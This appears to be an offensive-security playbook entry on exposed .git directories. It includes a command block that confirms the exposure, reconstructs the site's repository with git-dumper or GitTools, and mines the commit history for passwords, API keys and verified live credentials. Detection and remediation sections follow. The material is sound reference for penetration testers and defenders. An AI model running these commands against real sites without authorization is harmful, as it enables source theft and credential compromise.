---
id: IA-EXPOSED-GIT-REPO
title: "Exposed .git Directory Source Disclosure and Credential Recovery"
category: initial-access
attack: ["T1190", "T1552.001", "T1083"]
platforms: ["web", "network"]
tags: ["git", "source-disclosure", "secrets", "recon"]
tools: ["git-dumper", "GitTools", "curl", "trufflehog"]
risk: medium
---
# Exposed .git Directory Source Disclosure and Credential Recovery

> **ATT&CK:** T1190, T1552.001, T1083 · **Category:** Initial Access · **Platforms:** web, network · **OPSEC risk:** medium

## Overview

When a site is deployed by git clone/pull, the .git directory is often left web-accessible under the document root. Because Git object and pack files are static, an attacker can download them and fully reconstruct the application source code and its entire commit history. The recovered history commonly contains hard-coded credentials, API keys, internal hostnames and vulnerable logic that enable or accelerate a foothold.

## Commands

```bash
# A response like 'ref: refs/heads/main' confirms the .git directory is exposed.
curl -s "http://<TARGET>/.git/HEAD"
# Reconstruct the full repository (works even when directory listing is disabled).
git-dumper "http://<TARGET>/.git/" ./loot
# GitTools alternative: pull objects, then extract each commit into separate source trees.
bash gitdumper.sh "http://<TARGET>/.git/" ./dump && bash extractor.sh ./dump ./src
# Restore the working tree from objects and review all branches/commits.
git -C ./loot checkout -- . && git -C ./loot log --oneline --all
# Grep the full history for secrets that may have been committed then 'removed'.
git -C ./loot log -p --all | grep -iE "password|passwd|api[_-]?key|secret|token|aws_access"
# Automated, high-signal secret discovery across the recovered history (--only-verified restricts output to live, confirmed credentials).
trufflehog git file://./loot --only-verified
```

## Detection & OPSEC

Reconstructing a repo generates hundreds to thousands of sequential GET requests to /.git/objects/... and /.git/refs/... from a single source IP in a short window — a very recognisable pattern in web access logs and to any WAF or rate-limiter. Requests for /.git/HEAD and /.git/config are themselves common scanner signatures and are often alerted on. The activity is read-only against the web tier but noisy; credential reuse afterward is where it becomes high-impact.

## Remediation

Deny web access to .git (and .svn/.hg) at the server — e.g. a location block returning 403/404 — and, better, never deploy the VCS metadata: build and ship an artifact or use 'git archive' / export instead of a live working tree. Keep secrets out of source entirely (environment variables or a secrets manager), add them to .gitignore, and immediately rotate any credential found in history, since purging the commit does not undo prior exposure. Scan repos with pre-commit secret scanners and monitor for bursts of /.git/ requests.

## References

- https://github.com/arthaud/git-dumper
- https://attack.mitre.org/techniques/T1552/001/
- https://book.hacktricks.xyz/network-services-pentesting/pentesting-web

